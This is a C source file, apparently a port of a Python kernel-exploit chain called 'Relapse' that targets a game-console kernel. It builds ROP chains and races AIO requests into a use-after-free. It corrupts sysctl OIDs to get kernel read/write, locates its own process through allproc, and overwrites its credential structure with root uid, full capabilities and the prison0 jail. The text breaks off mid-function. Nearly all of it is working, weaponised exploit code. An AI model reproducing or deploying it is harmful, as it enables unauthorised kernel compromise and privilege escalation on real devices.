/* Relapse kernel-exploit orchestrator — port of chains/relapse.py.
 * Stage ROP builders are in bp_relapse_stages.c; this file drives the TCP
 * conversation (AIO multi-wait mode-0 UAF -> sysctl OID R/W -> priv-esc ->
 * mega shellcode load/launch -> ShellCore segment repair). */
#include "bp_relapse.h"
#include <string.h>

/* rop.py module constants (universal across firmware). */
#define PROC_P_UCRED   0x40
#define PROC_P_FD      0x48
#define PROC_P_PID     0xBC
#define PROC_P_DYNLIB  0x3E8
#define UCRED_CR_UID      0x04
#define UCRED_CR_RUID     0x08
#define UCRED_CR_SVUID    0x0C
#define UCRED_CR_NGROUPS  0x10
#define UCRED_CR_RGID     0x14
#define UCRED_CR_SVGID    0x18
#define UCRED_CR_PRISON   0x30
#define UCRED_CR_SCECAPS1 0x60
#define UCRED_CR_SCECAPS0 0x68
#define JB_ATTR 0x80

#define RELOAD_SIZE 0xC000u
#define POST_RETURN_REPAIR_OFFSET 0x2000u

/* ── Deterministic builders (host-parity tested) ─────────────────────── */

size_t bp_relapse_bootstrap_chain(const bp_fw_t *f, uint64_t N, uint64_t LC,
                                  uint64_t LK_base, uint64_t base,
                                  uint8_t *out, size_t cap) {
    uint64_t BUF = N + f->sn->buf_recv;
    uint64_t CHAIN_B = N + f->sn->buf_recv + 0x41E90;
    uint64_t CONN_FD_LOC = BUF + 0x1000;

    bp_rop r;
    bp_rop_init(&r, f, N, LC, LK_base, base, BP_ROP_DEFAULT_FD);

    size_t mp_slot = bp_rop_pos(&r) + 8;
    bp_rop_pop_rdi(&r, 0); bp_rop_pop_rsi(&r, 0); bp_rop_call_lk(&r, f->lk->pipe2);
    bp_rop_repair_net_state(&r);

    bp_rop_nop(&r);
    size_t m0 = bp_rop_pos(&r) + 8;
    bp_rop_pop_rdi(&r, 0); bp_rop_call_n(&r, f->sn->sendnotif);

    size_t buf_slot = bp_rop_tcp_send(&r, 8);

    bp_rop_reload_loop(&r, CHAIN_B, RELOAD_SIZE, CONN_FD_LOC, 0, NULL, NULL);

    uint8_t echob[8];
    bp_wle32(echob, 0xDEADBEEF); bp_wle32(echob + 4, 0xCAFEF00D);
    size_t echo = bp_rop_place(&r, echob, 8);
    bp_rop_zeros_blk(&r, 1400);
    size_t mp = bp_rop_zeros_blk(&r, 8);
    size_t s0 = bp_rop_place(&r, "RELAPSE BOOT\x00", 13);

    bp_rop_set(&r, mp_slot, bp_rop_addr(&r, mp));
    bp_rop_set(&r, m0, bp_rop_addr(&r, s0));
    bp_rop_set(&r, buf_slot, bp_rop_addr(&r, echo));

    size_t len; const uint8_t *p = bp_rop_build(&r, 0, &len);
    size_t ret = 0;
    if (!r.error && len <= cap) { memcpy(out, p, len); ret = len; }
    bp_rop_free(&r);
    return ret;
}

void bp_relapse_pack_repair_args(uint64_t read_ptr, uint64_t write_ptr,
                                 const int32_t fds[4],
                                 uint64_t seg_addr_field, uint64_t orig_addr,
                                 uint64_t seg_size_field, uint64_t orig_size,
                                 uint8_t out[BP_REPAIR_ARGS_LEN]) {
    /* struct.pack('<QQ4i4QiI2Q', read, write, fds*4,
     *             seg_addr_field, orig_addr, seg_size_field, orig_size,
     *             -1, 0, 0, 0) */
    memset(out, 0, BP_REPAIR_ARGS_LEN);
    bp_wle64(out + 0x00, read_ptr);
    bp_wle64(out + 0x08, write_ptr);
    bp_wle32(out + 0x10, (uint32_t)fds[0]);
    bp_wle32(out + 0x14, (uint32_t)fds[1]);
    bp_wle32(out + 0x18, (uint32_t)fds[2]);
    bp_wle32(out + 0x1C, (uint32_t)fds[3]);
    bp_wle64(out + 0x20, seg_addr_field);
    bp_wle64(out + 0x28, orig_addr);
    bp_wle64(out + 0x30, seg_size_field);
    bp_wle64(out + 0x38, orig_size);
    bp_wle32(out + 0x40, 0xFFFFFFFF);   /* i -1 */
    bp_wle32(out + 0x44, 0);            /* I 0 */
    bp_wle64(out + 0x48, 0);            /* Q 0 */
    bp_wle64(out + 0x50, 0);            /* Q 0 */
}

/* post_esc.bin's baked-in 13.20 mcpy-relative displacements. */
static const struct { uint32_t old; uint32_t delta; } POST_ESC_DISPS[] = {
    {0x33B88, 0x00}, {0x33B90, 0x08}, {0x33BE0, 0x58},
    {0x33BB8, 0x30}, {0x33BBC, 0x34}, {0x33BC0, 0x38},
};

int bp_relapse_patch_post_esc(const bp_fw_t *f, const uint8_t *in, size_t n,
                              uint8_t *out) {
    memcpy(out, in, n);
    uint64_t base = f->sn->session_head - f->sn->plt_memcpy;
    for (size_t k = 0; k < sizeof(POST_ESC_DISPS) / sizeof(POST_ESC_DISPS[0]); k++) {
        uint8_t pat[4]; bp_wle32(pat, POST_ESC_DISPS[k].old);
        size_t found = (size_t)-1; int count = 0;
        for (size_t i = 0; i + 4 <= n; i++) {
            if (memcmp(out + i, pat, 4) == 0) { if (count == 0) found = i; count++; }
        }
        if (count != 1) return -1;
        bp_wle32(out + found, (uint32_t)(base + POST_ESC_DISPS[k].delta));
    }
    return 0;
}

size_t bp_relapse_pack_mega2_args(const bp_fw_t *f, const bp_mega2_in *in,
                                  uint8_t *out, size_t cap) {
    const bp_relapse_t *ro = f->rp;
    size_t total = 0x160 + (size_t)in->cleanup_n * 4 + (size_t)in->aio_fds_n * 4 + 0x38;
    if (total > cap) return 0;
    memset(out, 0, total);

    bp_wle64(out + 0x00, in->LK_base + f->lk->sysctl);
    bp_wle64(out + 0x08, in->LK_base + f->lk->pipe2);
    bp_wle64(out + 0x10, in->LK_base + f->lk->close);
    bp_wle64(out + 0x18, in->LK_base + f->lk->aio_multi_cancel);
    for (int i = 0; i < 4; i++) bp_wle32(out + 0x20 + i * 4, (uint32_t)in->mib_cpus[i]);
    for (int i = 0; i < 4; i++) bp_wle32(out + 0x30 + i * 4, (uint32_t)in->mib_maxcpus[i]);
    for (int i = 0; i < 4; i++) {
        int v = (i < in->mib_oidc_len) ? in->mib_oidc[i] : 0;
        bp_wle32(out + 0x40 + i * 4, (uint32_t)v);
    }
    bp_wle32(out + 0x50, 3); bp_wle32(out + 0x54, 3);
    bp_wle32(out + 0x58, (uint32_t)in->mib_oidc_len); bp_wle32(out + 0x5C, 0);
    bp_wle64(out + 0x60, in->fd_ptr);
    bp_wle64(out + 0x68, in->found_proc);
    bp_wle32(out + 0x70, (uint32_t)ro->proc_aio_info);
    bp_wle32(out + 0x74, (uint32_t)ro->aio_group.waiters);
    bp_wle32(out + 0x78, (uint32_t)ro->oid_original_kind); bp_wle32(out + 0x7C, 0);
    bp_wle64(out + 0x80, in->oid_c_kind_addr);
    bp_wle64(out + 0x88, in->oid_c_arg1_addr);
    bp_wle32(out + 0x90, in->saved_oid_c_arg1[0]); bp_wle32(out + 0x94, in->saved_oid_c_arg1[1]);
    bp_wle64(out + 0x98, in->oid_b_kind);
    bp_wle64(out + 0xA0, in->oid_b_arg1);
    bp_wle32(out + 0xA8, in->saved_oid_b_arg1[0]); bp_wle32(out + 0xAC, in->saved_oid_b_arg1[1]);
    bp_wle64(out + 0xB0, in->oid_a_kind);
    bp_wle64(out + 0xB8, in->oid_a_arg1);
    bp_wle32(out + 0xC0, in->saved_oid_a_arg1[0]); bp_wle32(out + 0xC4, in->saved_oid_a_arg1[1]);
    bp_wle32(out + 0xC8, (uint32_t)in->cleanup_n); bp_wle32(out + 0xCC, (uint32_t)in->aio_fds_n);
    bp_wle64(out + 0xD0, in->LK_base + f->lk->jitshm_create);
    bp_wle64(out + 0xD8, in->LK_base + f->lk->mmap);
    bp_wle64(out + 0xE0, in->N + f->sn->plt_pthread_create);
    bp_wle64(out + 0xE8, in->N + f->sn->plt_pthread_join);
    bp_wle64(out + 0xF0, in->N + f->sn->plt_memcpy);
    bp_wle64(out + 0xF8, in->allproc_addr);
    bp_wle64(out + 0x100, in->kexp_staging);
    bp_wle32(out + 0x108, in->kexp_size); bp_wle32(out + 0x10C, in->elfldr_size);
    bp_wle64(out + 0x110, in->elfldr_staging);
    bp_wle64(out + 0x118, in->ucred);
    for (int i = 0; i < 13; i++) bp_wle32(out + 0x120 + i * 4, in->orig_ucred[i]);
    /* +0x154..0x160 padding already zero */
    size_t off = 0x160;
    for (int i = 0; i < in->cleanup_n; i++) { bp_wle32(out + off, in->cleanup_ids[i]); off += 4; }
    for (int i = 0; i < in->aio_fds_n; i++) { bp_wle32(out + off, in->valid_aio_fds[i]); off += 4; }
    /* trailing 0x38 output struct already zero */
    return total;
}

/* ── Interactive orchestrator ─────────────────────────────────────────── */

typedef struct {
    bp_relapse_ctx    *c;
    const bp_fw_t     *f;
    const bp_relapse_t *ro;
    const bp_tune_t   *tune;
    const bp_kernel_t *ko;
    uint64_t N, LC, LK, kbase;
    uint64_t CONN_FD_LOC, SCRATCH, CHAIN_A, CHAIN_B;
    int      next_b;          /* 1 == 'B' is current */
    uint32_t window_high;
    bp_sctx  base;            /* fixed-field template */
} orch;

static uint64_t curd(orch *o) { return o->next_b ? o->CHAIN_B : o->CHAIN_A; }
static uint64_t othd(orch *o) { return o->next_b ? o->CHAIN_A : o->CHAIN_B; }

static void sc_cur(orch *o, bp_sctx *sc) {
    *sc = o->base;
    sc->SCRATCH = o->SCRATCH;
    sc->CONN_FD_LOC = o->CONN_FD_LOC;
    sc->cur_dest = curd(o);
    sc->reload_dest = othd(o);
}

static int txr(orch *o, const uint8_t *b, size_t n) {
    return o->c->t.send(o->c->t.ctx, b, n) < 0 ? -1 : 0;
}
static int rxt(orch *o, uint8_t *b, size_t n, int to) {
    return o->c->t.recv_exact(o->c->t.ctx, b, n, to) < 0 ? -1 : 0;
}
static int rxn(orch *o, uint8_t *b, size_t n) { return rxt(o, b, n, 10000); }
static void dly(orch *o, int ms) { if (o->c->t.delay_ms) o->c->t.delay_ms(o->c->t.ctx, ms); }

/* wrap chain into the current dest, pad to RELOAD_SIZE, send, flip slot. */
static int send_chain(orch *o, const uint8_t *chain, size_t len) {
    static uint8_t pl[RELOAD_SIZE];
    size_t plen = bp_wrap(pl, sizeof(pl), chain, len, curd(o));
    if (plen == 0 || plen > RELOAD_SIZE) return -1;
    memset(pl + plen, 0, RELOAD_SIZE - plen);
    int rc = txr(o, pl, RELOAD_SIZE);
    o->next_b = !o->next_b;
    return rc;
}

/* Build+send one stage chain. Returns -1 on transport error. */
#define SEND(expr) do {                                                  \
    bp_rop _r; size_t _l; bp_sctx _sc; sc_cur(o, &_sc);                  \
    const uint8_t *_p = expr; int _rc = send_chain(o, _p, _l);          \
    bp_rop_free(&_r);                                                    \
    if (_rc < 0) return -1;                                             \
} while (0)

static int send_done_halt(orch *o, const char *msg) {
    SEND(bp_stage_done(&_sc, &_r, msg, 1, &_l));
    return 0;
}

/* Send raw bytes then zero-fill to a 16-byte multiple. */
static int send_padded(orch *o, const uint8_t *p, size_t len) {
    if (txr(o, p, len) < 0) return -1;
    size_t pad = ((len + 0xF) & ~(size_t)0xF) - len;
    static const uint8_t z[16] = {0};
    if (pad && txr(o, z, pad) < 0) return -1;
    return 0;
}
static int send_zeros(orch *o, size_t n) {
    static const uint8_t z[256] = {0};
    while (n) { size_t c = n > sizeof(z) ? sizeof(z) : n; if (txr(o, z, c) < 0) return -1; n -= c; }
    return 0;
}

/* ── kernel R/W via the sysctl OID window ── */

static int set_window_high(orch *o, uint32_t hi) {
    if (hi == o->window_high) return 0;
    SEND(bp_stage_kwrite32_oidc(&_sc, &_r, hi, &_l));
    uint8_t b1[1]; if (rxn(o, b1, 1) < 0) return -1;
    o->window_high = hi;
    return 0;
}
static int kwrite32_batch(orch *o, const uint64_t *addrs, const uint32_t *vals, int n) {
    if (set_window_high(o, (uint32_t)((addrs[0] >> 32) & 0xFFFFFFFF)) < 0) return -1;
    SEND(bp_stage_kwrite32_batch(&_sc, &_r, addrs, vals, n, &_l));
    uint8_t b1[1]; return rxn(o, b1, 1);
}
static int kread32_batch(orch *o, const uint64_t *addrs, int n, uint32_t *out) {
    if (set_window_high(o, (uint32_t)((addrs[0] >> 32) & 0xFFFFFFFF)) < 0) return -1;
    SEND(bp_stage_kread_batch(&_sc, &_r, addrs, n, &_l));
    uint8_t data[16 * 8];
    if (rxn(o, data, (size_t)n * 8) < 0) return -1;
    for (int i = 0; i < n; i++) out[i] = bp_rle32(data + i * 8);
    return 0;
}
static int kread64(orch *o, uint64_t addr, uint64_t *out) {
    uint64_t pair[2] = { addr, addr + 4 }; uint32_t v[2];
    if (kread32_batch(o, pair, 2, v) < 0) return -1;
    *out = (uint64_t)v[0] | ((uint64_t)v[1] << 32);
    return 0;
}
static int kread64_batch(orch *o, const uint64_t *addrs, int n, uint64_t *out) {
    uint64_t flat[16]; uint32_t v[16];
    if (n * 2 > 16) return -1;
    for (int i = 0; i < n; i++) { flat[i * 2] = addrs[i]; flat[i * 2 + 1] = addrs[i] + 4; }
    if (kread32_batch(o, flat, n * 2, v) < 0) return -1;
    for (int i = 0; i < n; i++) out[i] = (uint64_t)v[i * 2] | ((uint64_t)v[i * 2 + 1] << 32);
    return 0;
}

/* ── UAF helpers ── */

static int claim_fresh_group(orch *o, uint32_t *ids_out, int *count_out,
                             uint32_t *aio_fds, int *aio_fds_n) {
    int waiter = (int)o->tune->waiters;
    int n_batches = (waiter + 3) / 4 + 1;
    int total = 0;
    for (int bi = 0; bi < n_batches; bi++) {
        SEND(bp_stage_setup_batch(&_sc, &_r, bi + 100, 4, &_l));
        uint8_t hdr[4]; if (rxn(o, hdr, 4) < 0) return -1;
        int n = (int)bp_rle32(hdr);
        uint8_t idsd[4 * 4], pairs[4 * 8];
        if (rxn(o, idsd, (size_t)n * 4) < 0) return -1;
        uint8_t st[4 * 4]; if (rxn(o, st, (size_t)n * 4) < 0) return -1;  /* states */
        (void)st;
        if (rxn(o, pairs, (size_t)n * 8) < 0) return -1;
        for (int j = 0; j < n; j++) {
            if (total < 64) ids_out[total++] = bp_rle32(idsd + j * 4);
            if (*aio_fds_n < 256) aio_fds[(*aio_fds_n)++] = bp_rle32(pairs + j * 8);
            if (*aio_fds_n < 256) aio_fds[(*aio_fds_n)++] = bp_rle32(pairs + j * 8 + 4);
        }
        if (total >= waiter) break;
    }
    *count_out = total < waiter ? total : waiter;
    return 0;
}

static void pack_ids(const uint32_t *ids, int n, uint8_t *out) {
    for (int i = 0; i < n; i++) bp_wle32(out + i * 4, ids[i]);
}

/* returns 1 writable, 0 not, -1 transport error */
static int arm_oid(orch *o, const uint8_t *group_ids, int group_count,
                   uint64_t t1_rva, uint64_t t2_rva, const char *name) {
    const uint32_t TEST_VAL = 0x41414141;
    for (int attempt = 0; attempt < 5; attempt++) {
        SEND(bp_stage_write_test(&_sc, &_r, name, TEST_VAL, &_l));
        uint8_t d[12]; if (rxn(o, d, 12) < 0) return -1;
        uint32_t orig = bp_rle32(d), rb = bp_rle32(d + 4);
        if (rb == TEST_VAL) {
            SEND(bp_stage_write_test(&_sc, &_r, name, orig, &_l));
            if (rxn(o, d, 12) < 0) return -1;
            return 1;
        }
        SEND(bp_stage_race_load(&_sc, &_r, group_ids, group_count, t1_rva, t2_rva, &_l));
        uint8_t b4[4]; if (rxn(o, b4, 4) < 0) return -1;
        SEND(bp_stage_race_fire(&_sc, &_r, group_count, 0, &_l));
        uint8_t rvd[8]; if (rxn(o, rvd, 8) < 0) return -1;
        uint8_t states[10 * 4]; if (rxn(o, states, (size_t)group_count * 4) < 0) return -1;
        int first_pending = -1;
        for (int i = 0; i < group_count; i++) {
            uint32_t s = bp_rle32(states + i * 4) & 0xFFFF;
            if (s == 1 || s == 2) { first_pending = i; break; }
        }
        if (first_pending < 0) continue;
        int heads = group_count - 1;
        for (int ci = 0; ci < heads; ci++) {
            if (ci == first_pending) continue;
            SEND(bp_stage_cancel_and_test(&_sc, &_r, group_ids, ci, name, TEST_VAL, &_l));
            if (rxn(o, d, 12) < 0) return -1;
            orig = bp_rle32(d); rb = bp_rle32(d + 4);
            if (rb == TEST_VAL) {
                SEND(bp_stage_write_test(&_sc, &_r, name, orig, &_l));
                if (rxn(o, d, 12) < 0) return -1;
                return 1;
            }
        }
    }
    return 0;
}

/* returns 1 steered, 0 not, -1 transport error */
static int steer_window(orch *o, const uint8_t *group_ids, int group_count) {
    const bp_relapse_t *ro = o->ro;
    SEND(bp_stage_race_load(&_sc, &_r, group_ids, group_count,
                            ro->oid_a.arg1Byte1, ro->oid_b.visible, &_l));
    uint8_t b4[4]; if (rxn(o, b4, 4) < 0) return -1;
    SEND(bp_stage_race_fire(&_sc, &_r, group_count, 0, &_l));
    uint8_t rvd[8]; if (rxn(o, rvd, 8) < 0) return -1;
    uint8_t states[10 * 4]; if (rxn(o, states, (size_t)group_count * 4) < 0) return -1;
    int first_pending = -1;
    for (int i = 0; i < group_count; i++)
        if ((bp_rle32(states + i * 4) & 0xFFFF) == 1) { first_pending = i; break; }
    if (first_pending < 0) return 0;
    SEND(bp_stage_cancel_read(&_sc, &_r, group_ids, first_pending, "kern.smp.cpus", &_l));
    uint8_t d[8]; if (rxn(o, d, 8) < 0) return -1;
    uint32_t read_val = bp_rle32(d + 4);
    uint32_t expected = (uint32_t)((o->kbase + ro->oid_b.arg1Value) & 0xFFFFFFFF);
    return read_val == expected ? 1 : 0;
}

/* ── work-area relocation ── */

static int abort_reloc(orch *o) {
    uint8_t ca[8]; bp_wle64(ca, o->CHAIN_A);
    txr(o, ca, 8);                 /* best effort */
    SEND(bp_stage_done(&_sc, &_r, "CLEANUP", 1, &_l));   /* park */
    return -1;
}

static int relocate_workarea(orch *o) {
    if (!o->next_b) return -1;     /* must be first stage */
    SEND(bp_stage_relocate_workarea(&_sc, &_r, 0x20000, &_l));
    uint8_t reply[8]; if (rxn(o, reply, 8) < 0) return abort_reloc(o);
    uint64_t base = bp_rle64(reply);
    if (!(base >= 0x10000 && base < ((1ULL << 47) - 0x20000) && base % 0x4000 == 0))
        return abort_reloc(o);
    uint64_t selected = base + 0x4000;
    uint8_t selb[8]; bp_wle64(selb, selected);
    if (txr(o, selb, 8) < 0) return -1;

    o->SCRATCH = base + 0x1000;
    o->CHAIN_A = selected;
    o->CHAIN_B = base + 0x10000;

    uint64_t new_fd_loc = base + 0x3000;
    SEND(bp_stage_copy_conn_fd(&_sc, &_r, new_fd_loc, &_l));
    uint8_t ack[8]; if (rxn(o, ack, 8) < 0) return -1;
    uint64_t fd = bp_rle64(ack);
    if (!(fd > 2 && fd < 0x100000)) { send_done_halt(o, "CLEANUP"); return -1; }
    o->CONN_FD_LOC = new_fd_loc;
    return 0;
}

static int sort_unique_fds(const uint32_t *in, int n, uint32_t *out) {
    int m = 0;
    for (int i = 0; i < n; i++) {
        uint32_t fd = in[i];
        if (!(fd > 0 && fd < 0x10000)) continue;
        int dup = 0; for (int j = 0; j < m; j++) if (out[j] == fd) { dup = 1; break; }
        if (!dup) out[m++] = fd;
    }
    /* insertion sort */
    for (int i = 1; i < m; i++) {
        uint32_t v = out[i]; int j = i - 1;
        while (j >= 0 && out[j] > v) { out[j + 1] = out[j]; j--; }
        out[j + 1] = v;
    }
    return m;
}

/* ── main exploit flow ── */

static int run_exploit_impl(orch *o);

int bp_relapse_run(bp_relapse_ctx *c) {
    orch o; memset(&o, 0, sizeof(o));
    o.c = c; o.f = &c->fw;
    o.ro = c->fw.rp; o.ko = c->fw.kn; o.tune = &bp_relapse_tune;
    if (!o.ro || !o.ko) return -1;
    o.N = c->N; o.LC = c->LC; o.LK = c->LK_base; o.kbase = c->kbase;

    if (bp_sctx_init(&o.base, o.f, o.N, o.LC, o.LK, o.kbase, 1) != 0) return -1;
    o.SCRATCH = o.base.SCRATCH;
    o.CONN_FD_LOC = o.base.CONN_FD_LOC;
    o.CHAIN_A = o.N + o.f->sn->buf_recv + 0x7E90;
    o.CHAIN_B = o.N + o.f->sn->buf_recv + 0x41E90;
    o.next_b = 1;
    o.window_high = 0xFFFFFFFF;

    if (relocate_workarea(&o) != 0) return -1;
    return run_exploit_impl(&o);
}

static uint64_t roundup(uint64_t v, uint64_t a) { return (v + a - 1) & ~(a - 1); }

static int run_exploit_impl(orch *o) {
    bp_relapse_ctx *c = o->c;
    const bp_relapse_t *ro = o->ro;
    const bp_dynlib_t *dl = &ro->dynlib;
    const uint32_t WR = ro->oid_writable_kind;

    /* Patch post_esc for this firmware. */
    static uint8_t post_esc[0x2000];
    if (c->post_esc_len >= POST_RETURN_REPAIR_OFFSET ||
        POST_RETURN_REPAIR_OFFSET + c->post_repair_len > 0x4000) return -1;
    if (c->post_esc_len > sizeof(post_esc)) return -1;
    if (bp_relapse_patch_post_esc(o->f, c->post_esc, c->post_esc_len, post_esc) < 0)
        return -1;

    uint32_t aio_fds[256]; int aio_fds_n = 0;
    uint32_t all_ids[64]; int all_n = 0;

    /* ── Park AIO workers ── */
    SEND(bp_stage_park_workers(&_sc, &_r, 0, 4, &_l));
    uint8_t b4[4]; if (rxn(o, b4, 4) < 0) return -1;
    uint8_t park_pair[8]; if (rxn(o, park_pair, 8) < 0) return -1;
    if (aio_fds_n < 256) aio_fds[aio_fds_n++] = bp_rle32(park_pair);
    if (aio_fds_n < 256) aio_fds[aio_fds_n++] = bp_rle32(park_pair + 4);

    /* ── Setup AIO requests (3 batches) ── */
    for (int bi = 0; bi < 3; bi++) {
        SEND(bp_stage_setup_batch(&_sc, &_r, bi, 4, &_l));
        uint8_t hdr[4]; if (rxn(o, hdr, 4) < 0) return -1;
        int n = (int)bp_rle32(hdr);
        uint8_t idsd[4 * 4], states[4 * 4], pairs[4 * 8];
        if (rxn(o, idsd, (size_t)n * 4) < 0) return -1;
        if (rxn(o, states, (size_t)n * 4) < 0) return -1;
        if (rxn(o, pairs, (size_t)n * 8) < 0) return -1;
        for (int i = 0; i < n; i++) {
            uint32_t st = bp_rle32(states + i * 4) & 0xFFFF;
            if ((st == 1 || st == 2) && all_n < 64) all_ids[all_n++] = bp_rle32(idsd + i * 4);
            if (aio_fds_n < 256) aio_fds[aio_fds_n++] = bp_rle32(pairs + i * 8);
            if (aio_fds_n < 256) aio_fds[aio_fds_n++] = bp_rle32(pairs + i * 8 + 4);
        }
    }
    if (all_n < 10) { send_done_halt(o, "SETUP FAIL"); return -1; }

    int group_count = all_n < 10 ? all_n : 10;
    uint8_t group_ids[64]; pack_ids(all_ids, group_count, group_ids);

    /* ── Arm OID A ── */
    int rA = arm_oid(o, group_ids, group_count, ro->oid_a.deadSink,
                     ro->oid_a.kindByte3, "kern.smp.cpus");
    if (rA < 0) return -1;
    if (rA == 0) { send_done_halt(o, "ARM A FAIL"); return -1; }

    /* ── Steer OID A ── */
    uint32_t steer_ids[64]; int steer_count = 0;
    if (claim_fresh_group(o, steer_ids, &steer_count, aio_fds, &aio_fds_n) < 0) return -1;
    uint8_t steer_pk[64]; pack_ids(steer_ids, steer_count, steer_pk);
    int rS = steer_window(o, steer_pk, steer_count);
    if (rS < 0) return -1;
    if (rS == 0) { send_done_halt(o, "STEER FAIL"); return -1; }

    /* ── Arm OID B ── */
    uint32_t arm_b_ids[64]; int arm_b_count = 0;
    if (claim_fresh_group(o, arm_b_ids, &arm_b_count, aio_fds, &aio_fds_n) < 0) return -1;
    uint8_t arm_b_pk[64]; pack_ids(arm_b_ids, arm_b_count, arm_b_pk);
    int rB = arm_oid(o, arm_b_pk, arm_b_count, ro->oid_a.deadSink,
                     ro->oid_b.kindByte3, "kern.smp.maxcpus");
    if (rB < 0) return -1;
    if (rB == 0) { send_done_halt(o, "ARM B FAIL"); return -1; }

    /* Collect cleanup ids + valid fds (used by the mega shellcode later). */
    uint32_t cleanup_ids[128]; int cleanup_n = 0;
    for (int i = 0; i < all_n; i++) cleanup_ids[cleanup_n++] = all_ids[i];
    for (int i = 0; i < steer_count; i++) cleanup_ids[cleanup_n++] = steer_ids[i];
    for (int i = 0; i < arm_b_count; i++) cleanup_ids[cleanup_n++] = arm_b_ids[i];
    uint32_t valid_fds[256];
    int valid_n = sort_unique_fds(aio_fds, aio_fds_n, valid_fds);

    /* ── Prepare OID C (high-writer) ── */
    uint64_t oid_c_kind_addr = o->kbase + ro->oid_c.kind;
    uint64_t oid_c_arg1_addr = o->kbase + ro->oid_c.arg1;
    uint64_t oid_b_arg1_hi_addr = o->kbase + ro->oid_b.arg1 + 4;
    {
        uint64_t a[3] = { oid_c_kind_addr, oid_c_arg1_addr, oid_c_arg1_addr + 4 };
        uint32_t v[3] = { WR, (uint32_t)(oid_b_arg1_hi_addr & 0xFFFFFFFF),
                          (uint32_t)((oid_b_arg1_hi_addr >> 32) & 0xFFFFFFFF) };
        if (kwrite32_batch(o, a, v, 3) < 0) return -1;
    }

    /* ── Save OID values + kernel globals ── */
    uint64_t allproc_sym = o->kbase + o->ko->allproc;
    uint32_t saved_a[2], saved_b[2], saved_c[2];
    uint64_t allproc_head;
    {
        uint64_t a[8] = {
            o->kbase + ro->oid_a.arg1, o->kbase + ro->oid_a.arg1 + 4,
            o->kbase + ro->oid_b.arg1, o->kbase + ro->oid_b.arg1 + 4,
            oid_c_arg1_addr, oid_c_arg1_addr + 4, allproc_sym, allproc_sym + 4,
        };
        uint32_t b[8]; if (kread32_batch(o, a, 8, b) < 0) return -1;
        saved_a[0] = b[0]; saved_a[1] = b[1];
        saved_b[0] = b[2]; saved_b[1] = b[3];
        saved_c[0] = b[4]; saved_c[1] = b[5];
        allproc_head = (uint64_t)b[6] | ((uint64_t)b[7] << 32);
    }

    /* ── Find our process ── */
    {
        bp_rop r;
        bp_rop_init(&r, o->f, o->N, o->LC, o->LK, curd(o) + 0x50, o->CONN_FD_LOC);
        bp_rop_align(&r); bp_rop_call_lk(&r, o->f->lk->getpid);
        bp_rop_pop_rdi(&r, o->SCRATCH + 0x1F00); bp_rop_store(&r);
        size_t bs = bp_rop_tcp_send(&r, 8); bp_rop_set(&r, bs, o->SCRATCH + 0x1F00);
        bp_rop_reload_loop(&r, othd(o), RELOAD_SIZE, o->CONN_FD_LOC, 0, NULL, NULL);
        size_t l; const uint8_t *p = bp_rop_build(&r, 0, &l);
        int rc = send_chain(o, p, l); bp_rop_free(&r); if (rc < 0) return -1;
    }
    uint8_t pidd[8]; if (rxn(o, pidd, 8) < 0) return -1;
    uint32_t our_pid = bp_rle32(pidd);

    uint64_t proc = allproc_head, found_proc = 0;
    for (int hop = 0; hop < 200; hop++) {
        uint64_t a[3] = { proc + PROC_P_PID, proc, proc + 4 };
        uint32_t v[3]; if (kread32_batch(o, a, 3, v) < 0) return -1;
        if (v[0] == our_pid) { found_proc = proc; break; }
        uint64_t next = (uint64_t)v[1] | ((uint64_t)v[2] << 32);
        if (next == 0 || next == allproc_head) break;
        proc = next;
    }
    if (!found_proc) { send_done_halt(o, "PROC NOT FOUND"); return -1; }

    uint64_t fields[3];
    {
        uint64_t a[3] = { found_proc + PROC_P_UCRED, found_proc + PROC_P_FD,
                          found_proc + PROC_P_DYNLIB };
        if (kread64_batch(o, a, 3, fields) < 0) return -1;
    }
    uint64_t ucred = fields[0], fd_ptr = fields[1], dynlib = fields[2];
    uint64_t rootvnode; if (kread64(o, fd_ptr + ro->filedesc.rdir, &rootvnode) < 0) return -1;

    /* ── Escalate privileges ── */
    uint32_t orig_ucred[13];
    {
        uint64_t a[13] = {
            ucred + UCRED_CR_UID, ucred + UCRED_CR_RUID, ucred + UCRED_CR_SVUID,
            ucred + UCRED_CR_NGROUPS, ucred + UCRED_CR_RGID, ucred + UCRED_CR_SVGID,
            ucred + UCRED_CR_SCECAPS0, ucred + UCRED_CR_SCECAPS0 + 4,
            ucred + UCRED_CR_SCECAPS1, ucred + UCRED_CR_SCECAPS1 + 4,
            ucred + UCRED_CR_PRISON, ucred + UCRED_CR_PRISON + 4, ucred + 0x80,
        };
        if (kread32_batch(o, a, 13, orig_ucred) < 0) return -1;
    }
    uint64_t prison0 = (uint64_t)orig_ucred[10] | ((uint64_t)orig_ucred[11] << 32);
    uint32_t new_attrs = (orig_ucred[12] & 0x00FFFFFF) | (JB_ATTR << 24);

    uint64_t dynlib_eboot; if (kread64(o, dynlib + dl->eboot, &dynlib_eboot) < 0) return -1;
    uint64_t eboot_segs; if (kread64(o, dynlib_eboot + dl->segments, &eboot_segs) < 0) return -1;
    uint64_t seg01[2];
    {
        uint64_t a[2] = { eboot_segs + dl->seg_addr, eboot_segs + dl->seg_size };
        if (kread64_batch(o, a, 2, seg01) < 0) return -1;
    }
    uint64_t orig_seg_addr = seg01[0], orig_seg_size = seg01[1];
    if (!(orig_seg_addr >= 0x10000 && orig_seg_addr < 0x800000000000ULL &&
          orig_seg_size >= 6 && orig_seg_size < 0x800000000000ULL - orig_seg_addr)) {
        send_done_halt(o, "INVALID STOCK SHELLCORE SEGMENT"); return -1;
    }

    {
        uint64_t a[13]; uint32_t v[13];
        a[0]=ucred+UCRED_CR_UID;      v[0]=0;
        a[1]=ucred+UCRED_CR_RUID;     v[1]=0;
        a[2]=ucred+UCRED_CR_SVUID;    v[2]=0;
        a[3]=ucred+UCRED_CR_NGROUPS;  v[3]=1;
        a[4]=ucred+UCRED_CR_RGID;     v[4]=0;
        a[5]=ucred+UCRED_CR_SVGID;    v[5]=0;
        a[6]=ucred+UCRED_CR_SCECAPS0;    v[6]=0xFFFFFFFF;
        a[7]=ucred+UCRED_CR_SCECAPS0+4;  v[7]=0xFFFFFFFF;
        a[8]=ucred+UCRED_CR_SCECAPS1;    v[8]=0xFFFFFFFF;
        a[9]=ucred+UCRED_CR_SCECAPS1+4;  v[9]=0xFFFFFFFF;
        a[10]=ucred+0x80;             v[10]=new_attrs;
        a[11]=ucred+UCRED_CR_PRISON;     v[11]=(uint32_t)(prison0 & 0xFFFFFFFF);
        a[12]=ucred+UCRED_CR_PRISON+4;   v[12]=(uint32_t)((prison0 >> 32) & 0xFFFFFFFF);
        if (kwrite32_batch(o, a, v, 13) < 0) return -1;
    }
    {
